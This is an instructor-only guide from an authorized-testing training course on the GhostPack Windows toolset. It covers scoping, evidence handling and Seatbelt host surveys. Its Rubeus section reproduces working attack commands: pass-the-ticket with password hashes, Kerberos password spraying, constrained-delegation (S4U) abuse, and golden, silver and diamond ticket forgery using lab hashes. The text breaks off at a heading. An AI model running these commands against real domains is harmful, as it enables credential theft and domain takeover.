---
id: EXT-010-CADRE
title: EXT-010 GhostPack Toolset Cadre Guide
type: course-extension-cadre-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-08-17
tags: [course-extension, ghostpack, windows, active-directory, sensitive, cadre-only]
extension: EXT-010-ghostpack-toolset
delivery_required: false
student_self_study: true
student_export_depth: standalone
presentation_required: false
sensitivity: sensitive
student_execution_boundary: lab-only-or-cadre-approved
cadre_controlled_components: 
  - credential-access-placeholders
  - ticket-manipulation-placeholders
  - certificate-abuse-placeholders
  - dpapi-secret-recovery-placeholders
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-17
---

# EXT-010 — GhostPack Toolset Cadre Guide

> [!danger] Cadre-only
> This guide supports instructor delivery, environment preparation, validation, recovery, and export-boundary review. Do not export it to students. The student quickstart is intentionally detailed and should be treated as the baseline reading for both students and cadre.

>[!info] Tool building
>GhostPack tools are not distributed as a release ready binaries. Tools have to be git cloned from original repository and then build locally. This follows the best practice.
## Delivery Intent

Use this extension to support optional learning without turning optional material into an assessment requirement. The student quickstart is a standalone guide; the cadre guide is the delivery-control delta.

Primary use: GhostPack toolset awareness and controlled Windows assessment validation.

## Delivery Modes

| Mode | Recommended use |
|---|---|
| Discussion and self-study support | Safe default when live time is limited |
| Guided hands-on practice | Use only with approved lab values and evidence expectations |
| Instructor-controlled demonstration | Use only after explicit boundary briefing and readiness validation |

## When to Use

Use this extension when:

- it supports an active course objective, lab condition, recovery need, or approved enrichment path;
- students have the prerequisite context to understand the boundary and evidence implications;
- required course content will not be displaced;
- the environment and accounts are known and authorized; and
- the cadre can validate setup, supervise execution where needed, and confirm cleanup.

## When Not to Use

Do not introduce this extension when:

- the cohort is behind on required module work;
- the rules of engagement do not explicitly permit the activity;
- the target systems, accounts, data, domains, shares, or tools are ambiguous;
- students may interpret the extension as permission for unsupervised external use;
- evidence storage or sanitization has not been defined; or
- monitoring, operational-impact, or cleanup requirements cannot be met.

## Student Export Boundary

Student export includes `01-student-quickstart.md` and any future files under `assets/approved-student-assets/`. Cadre guide, validation checklist, scripts, unapproved assets, solution notes, internal setup decisions, and instructor-only recovery notes remain excluded.

The student guide should remain detailed enough for self-study even when the extension is not delivered live. Do not reduce it to a summary merely because the extension is optional.

## Cadre-Controlled Components

- `credential-access-placeholders`
- `ticket-manipulation-placeholders`
- `certificate-abuse-placeholders`
- `dpapi-secret-recovery-placeholders`

## Delivery Checklist

1. Confirm authorization and scope.
2. Confirm student prerequisite knowledge.
3. Prepare lab-only or approved values.
4. Prepare evidence folder expectations.
5. Brief stop-work conditions.
6. Deliver discussion or hands-on practice according to the selected mode.
7. Validate student outputs only against approved objectives.
8. Confirm cleanup and final-state restoration.

## Recovery Guidance

If tool behavior, output volume, account impact, network pathing, or evidence sensitivity deviates from the approved plan, stop the activity, preserve only required logs, reset affected lab systems where needed, and document the deviation for course review.


EXT-010 — GhostPack Toolset

## How to Use This Extension

This is a sensitive extension. It is included so students understand the capability, risk, evidence implications, and stop-work boundaries. Run hands-on activity only in lab-only or explicitly cadre-approved scope.

Do not treat optional extension material as authorization to test public systems, production services, third-party infrastructure, personal accounts, real credentials, customer data, or unassigned networks. Replace placeholders only with instructor-approved or rules-of-engagement-approved values, and stop if scope, identity, routing, data handling, or monitoring expectations are unclear.

> [!important] Student package standard
> Course extensions are optional for live delivery but intentionally detailed for student export. Use this guide as post-course reference material only inside approved environments and with the same evidence, cleanup, and authorization discipline used during the course.

**Tools covered:** Seatbelt, Rubeus, Certify, SharpUp, SharpDPAPI  
**Manual focus:** C# Windows assessment tooling for host survey, Kerberos review, AD CS enumeration, local misconfiguration checks, DPAPI exposure awareness, evidence handling, and course-safe treatment of high-impact capabilities  
**Expected operator platform:** Windows workstation or Windows server inside an authorized lab or engagement scope  
**Related course extensions:** [[06-resources/course-extensions/EXT-006-windows-tooling/01-student-quickstart|EXT-006-windows-tooling]], [[06-resources/course-extensions/EXT-008-local-enum-and-share-discovery/01-student-quickstart|EXT-008-local-enum-and-share-discovery]], [[06-resources/course-extensions/EXT-009-ad-graph-and-powershell/01-student-quickstart|EXT-009-ad-graph-and-powershell]], [[06-resources/course-extensions/EXT-011-living-off-the-land-windows-native/01-student-quickstart|EXT-011-living-off-the-land-windows-native]]

> [!warning] Authorized-use boundary
> GhostPack tools can expose sensitive local and domain security data. Some tools include high-impact functionality related to authentication material, Kerberos tickets, certificate-based authentication, local privilege escalation, and DPAPI-protected secrets. Use these tools only inside a written scope, approved test window, and explicit rules of engagement.

> [!important] Sensitive capability handling in this course extension
> This course extension intentionally documents sensitive capability areas at a high level and uses the marker `<NOT SAFE FOR WORK>` where operational content would cross into credential access, ticket manipulation, certificate abuse, DPAPI secret recovery, or similarly high-impact activity. Those placeholders are left for instructor-controlled discussion, lab governance review, or defensive awareness notes.

---

## Introduction

GhostPack is a family of C# security assessment tools originally associated with SpecterOps research and tooling. The toolset is widely known in Windows and Active Directory assessment contexts because it provides native Windows executables for tasks that are otherwise often performed from Linux-based assessment systems or PowerShell-heavy workflows.

This course extension treats GhostPack as a professional assessment toolkit, not as a copy-paste offensive playbook. The purpose is to help students understand what each tool does, where it fits, what evidence it can produce, how to store that evidence, and which capability areas require special authorization.

>[!info] Tool building
>GhostPack tools are not distributed as a release ready binaries. Tools have to be git cloned from original repository and then build locally. This follows the best practice.

### What is GhostPack?

GhostPack is commonly used as a name for several Windows-focused C# tools, including:

| Tool | Primary role in this course extension |
|---|---|
| Seatbelt | Local host and user-context survey |
| Rubeus | Kerberos ticket visibility and Kerberos concept validation |
| Certify | Active Directory Certificate Services enumeration and template review |
| SharpUp | Local privilege-escalation misconfiguration enumeration |
| SharpDPAPI | DPAPI exposure awareness and protected-secret storage review |

The tools are not interchangeable. Each one maps to a different assessment question:

- **Seatbelt:** What does this Windows host reveal about its configuration, users, security controls, services, and local exposure?
- **Rubeus:** What Kerberos tickets and authentication behaviors are visible, and what do they imply about domain authentication?
- **Certify:** Is AD CS present, and are certificate templates or CA settings creating unnecessary authentication risk?
- **SharpUp:** Are there local Windows misconfigurations that support privilege-escalation findings?
- **SharpDPAPI:** What categories of DPAPI-protected material may exist, and why does credential hygiene matter?

### Why C# tooling?

C# tooling is useful in Windows assessments because it can run as a native Windows executable and can often avoid the operational friction of installing Python, loading PowerShell frameworks, or relying on a Linux-based attack host. In client environments where operators are given only a Windows workstation, C# tools can provide practical assessment coverage while still allowing binary hashing, version tracking, and controlled evidence handling.

C# tools are not automatically safer or quieter than alternatives. They are still third-party assessment tools and may be detected by endpoint controls, blocked by application control, or require explicit client approval. The value is portability and Windows-native execution, not invisibility.

### Current project state

GhostPack projects and documentation have evolved over time. Some repositories are actively referenced in modern training and assessment work, while others should be treated as security research tooling that may require local compilation, code review, version pinning, and careful compatibility testing.

For course delivery, always record:

- the exact repository or documentation source used;
- the commit, release, or build date;
- the binary hash;
- the .NET runtime requirement;
- whether the executable was compiled by the instructor, the student, or a trusted internal build process.

### Where it fits in an assessment

Use GhostPack after basic Windows context has been established with native tooling. In a structured assessment, the normal flow is:

1. Use [[06-resources/course-extensions/EXT-011-living-off-the-land-windows-native/01-student-quickstart|EXT-011-living-off-the-land-windows-native]] to establish host, user, network, and domain context.
2. Use Seatbelt or SharpUp for local host posture and misconfiguration leads.
3. Use [[06-resources/course-extensions/EXT-009-ad-graph-and-powershell/01-student-quickstart|EXT-009-ad-graph-and-powershell]] for AD graph collection and PowerShell validation.
4. Use Certify for AD CS-specific enumeration when certificate services are in scope.
5. Use Rubeus only for explicitly authorized Kerberos visibility and validation.
6. Treat SharpDPAPI as high-sensitivity awareness and instructor-controlled validation.

### Relationship to Windows-native tooling

GhostPack should complement Windows-native tooling, not replace it. In reports, native validation often communicates findings better to administrators because the commands and concepts map directly to supported Microsoft administration workflows.

Example pairing:

| GhostPack output | Native or administrative validation |
|---|---|
| Seatbelt host findings | `systeminfo`, `whoami`, `Get-MpComputerStatus`, Event Viewer, Services MMC |
| SharpUp local issue | `icacls`, `sc.exe`, `Get-Acl`, Services MMC, Autoruns |
| Certify template finding | Certification Authority MMC, `certutil`, AD PowerShell |
| Rubeus ticket visibility | `klist`, Kerberos policy review, domain controller logs |
| SharpDPAPI exposure category | Windows credential storage review, browser/application configuration review |

---

## General Operating Model

### Requirements

Minimum operational requirements:

- Windows workstation or server inside the approved assessment scope.
- Approved user context for the activity being performed.
- Written rules of engagement that state whether third-party tools are allowed.
- A dedicated working directory for tools.
- A dedicated evidence directory.
- A transcript or command log.
- A process for hashing tools and outputs.
- A decision on whether output can leave the environment.

Recommended command shell:

```powershell
powershell.exe
```

Recommended baseline checks:

```powershell
hostname
whoami
whoami /groups
whoami /priv
ipconfig /all
klist
```

### Typical privileges

| Privilege context | Practical meaning |
|---|---|
| Standard local user | Useful for many Seatbelt, SharpUp, Rubeus visibility, and Certify enumeration tasks |
| Local administrator | Provides broader local host visibility and access to protected configuration areas |
| Domain user | Often sufficient for many AD and AD CS enumeration checks |
| Privileged domain user | High-risk context; use only when explicitly required by the ROE |
| SYSTEM or service context | High-sensitivity context; use only in controlled labs or explicitly approved validation |

> [!warning] Privilege context changes evidence sensitivity
> Output collected from a privileged session can expose more sensitive data than output collected from a standard user session. Always record the user, host, privilege context, and purpose of the collection.

### Evidence folders

Recommended folder layout:

```text
C:\Engagements\<Client>\Tools\04-ghostpack\
  Seatbelt\
  Rubeus\
  Certify\
  SharpUp\
  SharpDPAPI\
  README-tool-versions.md
  checksums.txt

C:\Engagements\<Client>\Evidence\04-ghostpack\
  Seatbelt\
  Rubeus\
  Certify\
  SharpUp\
  SharpDPAPI\
  Sanitized-Report-Artifacts\
```

Transcript folder:

```text
C:\Engagements\<Client>\Evidence\00-transcripts\
```

### Tool verification

For each executable, record the hash before running it:

```powershell
cd C:\Engagements\<Client>\Tools\04-ghostpack
Get-FileHash .\Seatbelt\Seatbelt.exe -Algorithm SHA256
Get-FileHash .\Rubeus\Rubeus.exe -Algorithm SHA256
Get-FileHash .\Certify\Certify.exe -Algorithm SHA256
Get-FileHash .\SharpUp\SharpUp.exe -Algorithm SHA256
Get-FileHash .\SharpDPAPI\SharpDPAPI.exe -Algorithm SHA256
```

Create or update the versions file:

```powershell
notepad C:\Engagements\<Client>\Tools\04-ghostpack\README-tool-versions.md
```

Recommended `README-tool-versions.md` fields:

```text
Tool:
Version or commit:
Build date:
Source repository:
Compiled by:
SHA256:
Approved by:
Purpose:
```

### Transcripts

Start a transcript before running tool commands:

```powershell
$stamp = Get-Date -Format yyyyMMdd-HHmmss
Start-Transcript -Path "C:\Engagements\<Client>\Evidence\00-transcripts\ghostpack-$stamp.txt"
```

Stop the transcript when finished:

```powershell
Stop-Transcript
```

### Hashing outputs

Hash important output files:

```powershell
Get-ChildItem C:\Engagements\<Client>\Evidence\04-ghostpack -Recurse -File |
  Get-FileHash -Algorithm SHA256 |
  Out-File C:\Engagements\<Client>\Evidence\04-ghostpack\output-hashes.txt
```

### Evidence sensitivity

Treat the following as sensitive evidence:

- usernames, hostnames, domain names, and group memberships;
- local administrator membership;
- service names, service accounts, and service paths;
- scheduled tasks and autorun entries;
- AD CS template permissions and EKUs;
- Kerberos ticket metadata;
- certificate request details;
- DPAPI-protected material references;
- browser, application, or credential-storage references;
- any authentication material, ticket material, keys, certificates, private keys, or secret values.

> [!danger] Raw secrets and authentication material
> Do not paste raw secrets, ticket blobs, keys, certificates, private keys, or credential-derived artifacts into reports, tickets, chat systems, or screenshots unless the ROE explicitly requires it. Prefer masked evidence and summary statements.

### Cleanup

Common cleanup checklist:

```powershell
Get-Process Seatbelt,Rubeus,Certify,SharpUp,SharpDPAPI -ErrorAction SilentlyContinue
```

Then:

- stop any remaining tool process;
- stop transcript;
- move output files to the approved evidence directory;
- hash relevant outputs;
- remove temporary files when the ROE requires it;
- preserve approved evidence in encrypted storage;
- record exact command categories used;
- record any sensitive capability placeholders that were discussed but not executed.

---

## Seatbelt

### Overview

Seatbelt is a C# host-survey tool used to collect Windows configuration data relevant to security assessment. It is useful for situational awareness, local posture review, and evidence-driven triage before deeper tooling is introduced.

Seatbelt is most useful when students need to answer:

- Who am I on this host?
- What security controls are present?
- What services and scheduled tasks exist?
- What local users, groups, sessions, and configuration artifacts are visible?
- Are there obvious local misconfiguration leads?
- What evidence should be validated manually before reporting?

### History and current use

Seatbelt is part of the GhostPack family and is commonly used in Windows security assessment training and professional internal assessment workflows. It performs security-oriented host survey checks from both offensive and defensive perspectives.

For course use, treat Seatbelt as a structured host-triage tool rather than a substitute for manual enumeration. Students should compare Seatbelt output with native commands from [[06-resources/course-extensions/EXT-011-living-off-the-land-windows-native/01-student-quickstart|EXT-011-living-off-the-land-windows-native]].

### Capability matrix

| Capability                          | Typical assessment purpose                        |
| ----------------------------------- | ------------------------------------------------- |
| Host identity and OS survey         | Establish baseline host context                   |
| User and session context            | Understand current user and active sessions       |
| Security product review             | Identify Defender and security-control posture    |
| Service and task review             | Find configuration leads for validation           |
| File and directory artifact review  | Identify sensitive path or artifact leads         |
| Browser/application artifact review | Understand local exposure categories              |
| Credential-adjacent artifact review | Identify exposure categories, not recover secrets |

### Requirements

Typical requirements:

- Windows host in scope.
- Seatbelt executable approved for use.
- Standard user context for many checks.
- Elevated context for deeper local checks where permitted.
- Output directory available.

Recommended folder:

```text
C:\Engagements\<Client>\Tools\04-ghostpack\Seatbelt\
```

Recommended evidence folder:

```text
C:\Engagements\<Client>\Evidence\04-ghostpack\Seatbelt\
```

### Command Groups
>[!info] Usage
>For detailed usage see [README](https://github.com/GhostPack/Seatbelt).

**Note:** many commands do some type of filtering by default. Supplying the `-full` argument prevents filtering output. Also, the command group `all` will run all current checks.

For example, the following command will run ALL checks and returns ALL output:

`Seatbelt.exe -group=all -full`

### Usage Examples

Show help:

```powershell
cd C:\Engagements\<Client>\Tools\04-ghostpack\Seatbelt
.\Seatbelt.exe
```

Run a bounded host survey:

```powershell
.\Seatbelt.exe -group=system > C:\Engagements\<Client>\Evidence\04-ghostpack\Seatbelt\seatbelt-system.txt
```

Run user-context checks:

```powershell
.\Seatbelt.exe -group=user > C:\Engagements\<Client>\Evidence\04-ghostpack\Seatbelt\seatbelt-user.txt
```

Run service review:

```powershell
.\Seatbelt.exe "services" > C:\Engagements\<Client>\Evidence\04-ghostpack\Seatbelt\seatbelt-services.txt
```

Run scheduled task review:

```powershell
.\Seatbelt.exe "scheduledtasks" > C:\Engagements\<Client>\Evidence\04-ghostpack\Seatbelt\seatbelt-scheduledtasks.txt
```

Run a broader survey only when approved:

```powershell
.\Seatbelt.exe -group=all -full > C:\Engagements\<Client>\Evidence\04-ghostpack\Seatbelt\seatbelt-all.txt
```

> [!warning] Output volume
> Broad Seatbelt collection may capture more data than needed. Prefer focused checks tied to an assessment question.

### Command Arguments

Command that accept arguments have it noted in their description. To pass an argument to a command, enclose the command an arguments in double quotes.

For example, the following command returns 4624 logon events for the last 30 days:

`Seatbelt.exe "LogonEvents 30"`

The following command queries a registry three levels deep, returning only keys/valueNames/values that match the regex `.*defini.*`, and ignoring any errors that occur.

`Seatbelt.exe "reg \"HKLM\SOFTWARE\Microsoft\Windows Defender\" 3 .*defini.* true"`

### Output

Seatbelt can redirect its output to a file with the `-outputfile="C:\Path\file.txt"` argument. If the file path ends in .json, the output will be structured json.

For example, the following command will output the results of system checks to a txt file:

`Seatbelt.exe -group=system -outputfile="C:\Temp\system.txt"`

### Output interpretation

Seatbelt output should be treated as a lead-generation artifact. Students should avoid reporting tool output directly without validation.

Common interpretation workflow:

1. Identify the relevant section.
2. Extract only the lines that support the finding.
3. Validate with native commands or GUI administrative tools.
4. Determine whether the issue is actually exploitable or merely informational.
5. Map the result to business impact.
6. Store raw output as evidence but use summarized text in the report.

### Reporting

Good report language:

```text
Seatbelt identified local service and scheduled-task configuration details that were reviewed for misconfiguration. One service path required manual validation because it referenced a writable directory. The validated finding is documented separately with supporting ACL evidence.
```

Avoid:

```text
Seatbelt found many issues.
```

### Troubleshooting

| Symptom | Likely cause | Next step |
|---|---|---|
| Tool blocked by endpoint control | Application control or AV/EDR | Stop and confirm ROE handling |
| Empty or incomplete output | Insufficient privileges or unsupported check | Run focused native validation |
| Check name not recognized | Version mismatch | Run `-h` and document available checks |
| Output too large | Broad collection | Re-run focused checks only |
| Permission denied | User context limitation | Record limitation and request approved context if needed |

### Seatbelt sources

- SpecterOps Seatbelt documentation: https://docs.specterops.io/ghostpack-docs/Seatbelt-mdx/overview
- Seatbelt repository: https://github.com/GhostPack/Seatbelt

---

## Rubeus

### Overview

Rubeus is a C# toolset for Kerberos interaction and Kerberos assessment on Windows. In this course extension, Rubeus is used primarily for Kerberos visibility, ticket inspection, and controlled concept validation.

>[!info] Usage
>For detailed usage see [README]([https://github.com/GhostPack/Seatbelt](https://github.com/GhostPack/Rubeus)).
### Kerberos concepts

Students should understand the following before using Rubeus:

| Concept | Meaning |
|---|---|
| KDC | Key Distribution Center, normally provided by domain controllers |
| TGT | Ticket Granting Ticket used to request service tickets |
| TGS | Service ticket used to access a specific service |
| SPN | Service Principal Name that maps a service to an account |
| Encryption type | Cryptographic type used for ticket material |
| Ticket lifetime | Validity period for Kerberos tickets |
| Delegation | Mechanism allowing services to act on behalf of users under defined conditions |

Native baseline command:

```powershell
klist
```

Additional native review where available:

```powershell
klist sessions
```

### Capability matrix

| Capability        | Typical assessment purpose                       |
| ----------------- | ------------------------------------------------ |
| Ticket visibility | See current ticket context                       |
| Ticket inspection | Review ticket metadata and session context       |
| Ticket export     | Authentication material handling                 |
| Ticket import     | Authentication material manipulation             |
| Kerberoasting     | Service-ticket-based credential attack path      |
| AS-REP roasting   | Pre-authentication exposure validation           |
| S4U               | Delegation and constrained delegation validation |
| Delegation review | Understand delegation-related risk               |
| Ticket renewal    | Ticket lifecycle behavior                        |
| Ticket purge      | Session cleanup and ticket lifecycle review      |

### Requirements

Typical requirements:

- Windows domain context.
- Domain user session for normal ticket visibility.
- Rubeus executable approved for use.
- Clear ROE scope for Kerberos-related activity.
- Dedicated evidence directory.

Recommended folder:

```text
C:\Engagements\<Client>\Tools\04-ghostpack\Rubeus\
```

Recommended evidence folder:

```text
C:\Engagements\<Client>\Evidence\04-ghostpack\Rubeus\
```

### Safe capabilities

Show tool help or banner:

```powershell
cd C:\Engagements\<Client>\Tools\04-ghostpack\Rubeus
.\Rubeus.exe
```

Triage visible Kerberos ticket context:

```powershell
.\Rubeus.exe triage > C:\Engagements\<Client>\Evidence\04-ghostpack\Rubeus\rubeus-triage.txt
```

Compare with native ticket listing:

```powershell
klist > C:\Engagements\<Client>\Evidence\04-ghostpack\Rubeus\native-klist.txt
```

Use the comparison to teach the relationship between native Windows ticket visibility and tool-assisted Kerberos review.

### Ticket visibility

Assessment value:

- confirms whether the session has Kerberos tickets;
- identifies target services represented by tickets;
- supports discussion of user context and service access;
- helps students connect Kerberos concepts to actual Windows sessions.

Evidence to record:

- source host;
- operator user;
- timestamp;
- whether output came from `klist` or Rubeus;
- ticket count;
- high-level service categories;
- encryption type observations if relevant.

### Ticket inspection

Assessment value:

- helps students understand ticket lifetimes;
- supports review of encryption types;
- helps explain why service tickets map to services and SPNs;
- supports controlled discussion of delegation and session context.

Do not report raw ticket material. Report observations.

### Usage
#### Ticket requests and renewals

Breakdown of the ticket request commands:

|Command|Description|
|---|---|
|[asktgt](https://github.com/GhostPack/Rubeus#asktgt)|Request a ticket-granting-ticket (TGT) from a hash/key or password|
|[asktgs](https://github.com/GhostPack/Rubeus#asktgs)|Request a service ticket from a passed TGT|
|[renew](https://github.com/GhostPack/Rubeus#renew)|Renew (or autorenew) a TGT or service ticket|
|[brute](https://github.com/GhostPack/Rubeus#brute)|Perform a Kerberos-based password bruteforcing attack. 'spray' can also be used instead of 'brute'|
|[preauthscan](https://github.com/GhostPack/Rubeus#preauthscan)|Preform a scan for accounts that do not require Kerberos pre-authentication|

##### asktgt

The **asktgt** action will build raw AS-REQ (TGT request) traffic for the specified user and encryption key (`/rc4`, `/aes128`, `/aes256`, or `/des`). A `/password` flag can also be used instead of a hash - in this case `/enctype:X` will default to RC4 for the exchange, with `des|aes128|aes256` as options. If no `/domain` is specified, the computer's current domain is extracted, and if no `/dc` is specified the same is done for the system's current domain controller. If authentication is successful, the resulting AS-REP is parsed and the KRB-CRED (a .kirbi, which includes the user's TGT) is output as a base64 blob. The `/ptt` flag will "pass-the-ticket" and apply the resulting Kerberos credential to the current logon session. The `/luid:0xA..` flag will apply the ticket to the specified logon session ID (elevation needed) instead of the current logon session.

```powershell
C:\Rubeus>Rubeus.exe asktgt /user:dfm.a /rc4:2b576acbe6bcfda7294d6bd18041b8fe /ptt
```

Requesting a ticket via aes256_hmac hash for **[dfm.a@testlab.local](mailto:dfm.a@testlab.local)**, starting a new hidden process and applying the ticket to that logon session. **Note: elevation needed!**

```powershell
C:\Rubeus>Rubeus.exe asktgt /user:dfm.a /domain:testlab.local /aes256:e27b2e7b39f59c3738813a9ba8c20cd586
```

##### asktgs

The **asktgs** action will build/parse a raw TGS-REQ/TGS-REP service ticket request using the specified TGT `/ticket:X` supplied. This value can be a base64 encoding of a .kirbi file or the path to a .kirbi file on disk. If a `/dc` is not specified, the computer's current domain controller is extracted and used as the destination for the request traffic. The `/ptt` flag will "pass-the-ticket" and apply the resulting service ticket to the current logon session. One or more `/service:X` SPNs **must** be specified, comma separated.

Requesting a TGT for dfm.a and then using that ticket to request a service ticket for the "LDAP/primary.testlab.local" and "cifs/primary.testlab.local" SPNs:

```powershell
C:\Rubeus>Rubeus.exe asktgt /user:dfm.a /rc4:2b576acbe6bcfda7294d6bd18041b8fe
```

##### renew

The **renew** action will build/parse a raw TGS-REQ/TGS-REP TGT renewal exchange using the specified `/ticket:X` supplied. This value can be a base64 encoding of a .kirbi file or the path to a .kirbi file on disk. If a `/dc` is not specified, the computer's current domain controller is extracted and used as the destination for the renewal traffic. The `/ptt` flag will "pass-the-ticket" and apply the resulting Kerberos credential to the current logon session.

Note that TGTs MUST be renewed before their EndTime, within the RenewTill window.

```powershell
C:\Rubeus>Rubeus.exe renew /ticket:ticket.kirbi /ptt
```

The `/autorenew` flag will take an existing `/ticket:X` .kirbi file/blob, sleep until endTime-30 minutes, auto-renew the ticket and display the refreshed ticket blob. It will continue this renewal process until the allowable renew-till renewal window passes.

```powershell
C:\Rubeus>Rubeus.exe renew /ticket:doIFmjCCBZagAwIBBaEDAgEWoo...(snip)... /autorenew
```

##### brute

The **brute** action will perform a Kerberos-based password bruteforcing or password spraying attack. **spray** can also be used as the action name.

```powershell
C:\Rubeus>Rubeus.exe brute /password:Password123!! /noticket
```

##### preauthscan

The **preauthscan** action will send AS-REQ's for all usernames passed into the `/users` argument to discover accounts that do not require Kerberos pre-authentication.

```powershell
C:\Rubeus>Rubeus.exe preauthscan /users:uns.txt /domain:semperis.lab /dc:192.168.71.220
```

#### Constrained delegation abuse
Breakdown of the constrained delegation commands:

|Command|Description|
|---|---|
|[s4u](https://github.com/GhostPack/Rubeus#s4u)|Perform S4U2self and S4U2proxy actions|
##### s4u

The **s4u** action is nearly identical to [Kekeo](https://github.com/gentilkiwi/kekeo/)'s **tgs::s4u** functionality. If a user (or computer) account is configured for constrained delegation (i.e. has a SPN value in its msds-allowedtodelegateto field) this action can be used to abuse access to the target SPN/server. Constrained delegation is complex. For more information see [this post](http://www.harmj0y.net/blog/activedirectory/s4u2pwnage/) or Elad Shamir's ["Wagging the Dog"](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html) post.

A **TL;DR** explanation is that an account with constrained delegation enabled is allowed to request tickets _to itself_ as any user, in a process known as S4U2self. In order for an account to be allowed to do this, it has to have **TrustedToAuthForDelegation** enabled in it's useraccountcontrol property, something that only elevated users can modify by default. This ticket has the **FORWARDABLE** flag set by default. The service can then use this specially requested ticket to request a service ticket to any service principal name (SPN) specified in the account's **msds-allowedtodelegateto** field. So long story short, if you have control of an account with **TrustedToAuthForDelegation** set and a value in **msds-allowedtodelegateto**, you can pretend to be any user in the domain to the SPNs set in the account's **msds-allowedtodelegateto** field.

```powershell
C:\Rubeus>Rubeus.exe s4u /user:patsy /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:dfm.a
```

That forwardable ticket can then be used as a `/tgs:Y` parameter (base64 blob or .kirbi file) to execute the S4U2proxy process. A valid **msds-allowedtodelegateto** value for the account must be supplied (`/msdsspn:X`). Say the **[patsy@testlab.local](mailto:patsy@testlab.local)** account looks like this:

```powershell
PS C:\> Get-DomainUser patsy -Properties samaccountname,msds-allowedtodelegateto | Select -Expand msds-allowedtodelegateto
ldap/PRIMARY.testlab.local/testlab.local
ldap/PRIMARY
ldap/PRIMARY.testlab.local/TESTLAB
ldap/PRIMARY/TESTLAB
ldap/PRIMARY.testlab.local/DomainDnsZones.testlab.local
ldap/PRIMARY.testlab.local/ForestDnsZones.testlab.local
ldap/PRIMARY.testlab.local
```

Then the S4U2proxy abuse function (using the ticket from the previous S4U2self process) would be:

```powershell
C:\Rubeus>Rubeus.exe s4u /ticket:doIE+jCCBPagAwIBBaEDAgEWoo..(snip).. /msdsspn:"ldap/PRIMARY.testlab.local" /tgs:doIF2jCCBdagAwIBBaEDAgEWoo..(snip)..
```

Where `/ticket:X` is the TGT returned in the first step, and `/tgs` is the S4U2self ticket. Injecting the resulting ticket (manually with [Rubeus.exe ptt /ticket:X](https://github.com/GhostPack/Rubeus#ptt) or by supplying the `/ptt` flag to the **s4u** command) will allow you access the **ldap** service on primary.testlab.local _as if you are dfm.a_.

#### Ticket Forgery

Breakdown of the ticket forgery commands:

|Command|Description|
|---|---|
|[golden](https://github.com/GhostPack/Rubeus#golden)|Forge an ticket granting ticket (TGT)|
|[silver](https://github.com/GhostPack/Rubeus#silver)|Forge a service ticket, can also forge TGTs|
|[diamond](https://github.com/GhostPack/Rubeus#diamond)|Forge a diamond ticket|

There are many similarities between the `golden` and `silver` commands, the reason for them being separate is to simplfy the `golden` command. Service tickets can be much more complex than TGTs with different keys and extra sections, while TGTs can be forged with the `silver` command, `golden` provides fewer potential arguments as the features not relevent to TGTs are not present.

Most of the arguments for both of these commands are to set PAC fields and should be reasonably self explanitory.

##### golden

The **golden** action will forge a TGT for the user `/user:X` encrypting the ticket with the hash passed with `/des:X`, `/rc4:X`, `/aes128:X` or `/aes256:X` and using the same key to create the ServerChecksum and KDCChecksum. The various arguments to set fields manually are described above or the `/ldap` flag can be used to automatically retrieve the information from the domain controller.

```powershell
C:\Rubeus>Rubeus.exe golden /aes256:6a8941dcb801e0bf63444b830e5faabec24b442118ec60def839fd47a10ae3d5 /ldap /user:harmj0y /printcmd
```

Forging a TGT, explicitly setting everything on the command line:

```powershell
C:\Rubeus>Rubeus.exe golden /aes256:6A8941DCB801E0BF63444B830E5FAABEC24B442118EC60DEF839FD47A10AE3D5 /user:harmj0y /id:1106 /pgid:513 /domain:rubeus.ghostpack.local /sid:S-1-5-21-3237111427-1607930709-3979055039 /pwdlastset:"14/07/2021 02:07:12" /minpassage:1 /logoncount:16 /displayname:"Harm J0y" /netbios:RUBEUS /groups:513 /dc:PDC1.rubeus.ghostpack.local /uac:NORMAL_ACCOUNT,DONT_EXPIRE_PASSWORD,NOT_DELEGATED
```

##### silver

The **silver** action will forge a ticket for the user `/user:X` and service `/service:SPN`, encrypting the ticket with the hash passed with `/des:X`, `/rc4:X`, `/aes128:X` or `/aes256:X` and using the same key to create the ServerChecksum. If the `/krbkey:X` argument is passed this will be used to create the KDCChecksum and TicketChecksum (if the service is not **krbtgt/domain.com** or **domain.com** is different to the from the realm used within the ticket, ie. it is a referral ticket), otherwise the same key used to encrypt the ticket is used. If `krbenctype:X` is not passed, the same encryption type used by the service key is assumed for the KDCChecksum and TicketChecksum.

Forging a service ticket to **cifs/SQL1.rubeus.ghostpack.local** for the user **ccob** using the services _RC4_ password hash and signing the KDCChecksum and TicketChecksum with the proper KRBTGT _AES256_ key, using LDAP with alternate credentials to get the PAC information:

```powershell
C:\Rubeus>Rubeus.exe silver /service:cifs/SQL1.rubeus.ghostpack.local /rc4:f74b07eb77caa52b8d227a113cb649a6 /ldap /creduser:rubeus.ghostpack.local\Administrator
```

##### diamond

The **diamond** action will forge a diamond TGT by modifying a TGT requested for a user using the given arguments. First a TGT will be requested for the specified user and encryption key (`/rc4`, `/aes128`, `/aes256`, or `/des`). A `/password` flag can also be used instead of a hash - in this case `/enctype:X` will default to RC4 for the exchange, with `des|aes128|aes256` as options. Alternatively, PKINIT authentication is supported with the `/certificate:X` argument. When the private key within the PFX file is password protected, this password can be passed with the `/password:X` argument. Lastly, the `/tgtdeleg` flag can be passed to request a TGT using the tgtdeleg trick. The `/krbkey:X` argument is used to decrypt the ticket, resign it after the changes have been made, and rencrypt the ticket.

Creating a diamond TGT using a username and password:

```powershell
C:\Rubeus>Rubeus.exe diamond /krbkey:3111b43b220d2f4eb8e68fe7be1179ce69328c9071cba14bef4dbb02b1cfeb9c /user:loki /password:Mischief$ /enctype:aes /domain:marvel.local /dc:earth-dc.marvel.local /ticketuser:thor /ticketuserid:1104 /groups:512
```

#### Ticket Management

Breakdown of the ticket management commands:

|Command|Description|
|---|---|
|[ptt](https://github.com/GhostPack/Rubeus#ptt)|Apply a ticket to the current (or specified) logon session|
|[purge](https://github.com/GhostPack/Rubeus#purge)|Purge the current (or specified) logon session of Kerberos tickets|
|[describe](https://github.com/GhostPack/Rubeus#describe)|Describe a ticket base64 blob or .kirbi file|

##### ptt

